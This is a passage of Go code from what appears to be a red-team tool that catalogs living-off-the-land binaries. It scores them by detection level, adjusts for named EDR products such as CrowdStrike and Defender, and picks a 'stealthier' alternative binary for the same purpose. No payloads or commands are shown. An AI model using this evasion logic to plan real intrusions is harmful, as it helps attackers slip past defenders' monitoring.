	defer c.mu.RUnlock()

	seen := make(map[string]bool)
	for _, bin := range c.entries {
		for _, tag := range bin.Tags {
			seen[tag] = true
		}
	}

	var result []string
	for tag := range seen {
		result = append(result, tag)
	}
	sort.Strings(result)
	return result
}

func (c *Catalog) StealthyAlternative(bin LOLBin, env EnvironmentInfo) *LOLMatch {
	for _, purpose := range bin.Purposes {
		matches := c.Match(env, purpose)
		for _, m := range matches {
			if m.Binary.Name != bin.Name && detectionScore(m.Binary.Detection) < detectionScore(bin.Detection) {
				return &m
			}
		}
	}
	return nil
}

// --- helpers ---

func scoreBinary(bin LOLBin, _ LOLCommand, env EnvironmentInfo) float64 {
	score := 10.0

	switch bin.Detection {
	case DetectMinimal:
		score += 5
	case DetectLow:
		score += 3
	case DetectMedium:
		score += 1
	case DetectHigh:
		score -= 2
	case DetectCritical:
		score -= 5
	}

	for _, tool := range env.AvailableTools {
		if strings.EqualFold(tool, bin.Name) || strings.EqualFold(tool, strings.TrimSuffix(bin.Name, ".exe")) {
			score += 3
			break
		}
	}

	for _, edr := range env.EDRPresent {
		edrLower := strings.ToLower(edr)
		if strings.Contains(edrLower, "crowdstrike") || strings.Contains(edrLower, "sentinel") {
			if bin.Detection == DetectHigh || bin.Detection == DetectCritical {
				score -= 4
			}
		}
		if strings.Contains(edrLower, "defender") {
			if bin.Name == "powershell.exe" || bin.Name == "mshta.exe" {
				score -= 3
			}
		}
	}

	if bin.Privileges == "admin" && !env.IsServer {
		score -= 2
	}

	return score
}

func buildRationale(bin LOLBin, cmd LOLCommand, env EnvironmentInfo) string {
	parts := []string{
		fmt.Sprintf("%s (%s) for %s", bin.Name, bin.Detection, cmd.Purpose),
	}

	if len(env.EDRPresent) > 0 {
		parts = append(parts, fmt.Sprintf("EDR: %s present", strings.Join(env.EDRPresent, ", ")))
	}

	for _, tool := range env.AvailableTools {
		if strings.EqualFold(tool, bin.Name) || strings.EqualFold(tool, strings.TrimSuffix(bin.Name, ".exe")) {
			parts = append(parts, "tool confirmed available")
			break
		}
	}

	return strings.Join(parts, "; ")
}

func detectionScore(d DetectionLevel) int {
	switch d {
	case DetectMinimal:
		return 0
	case DetectLow:
		return 1
	case DetectMedium:
		return 2
	case DetectHigh:
		return 3
	case DetectCritical:
		return 4
	}
	return 2
}

func detectPlatform(os string) Platform {
	lower := strings.ToLower(os)
	switch {
	case strings.Contains(lower, "windows"):
		return PlatformWindows
	case strings.Contains(lower, "linux"), strings.Contains(lower, "ubuntu"), strings.Contains(lower, "centos"), strings.Contains(lower, "debian"):
		return PlatformLinux
	case strings.Contains(lower, "darwin"), strings.Contains(lower, "macos"), strings.Contains(lower, "mac"):
		return PlatformMacOS
	}
	return PlatformAll
}

func CurrentPlatform() Platform {
	switch runtime.GOOS {
	case "windows":
		return PlatformWindows
	case "linux":
		return PlatformLinux
	case "darwin":
		return PlatformMacOS
	}
	return PlatformAll
}
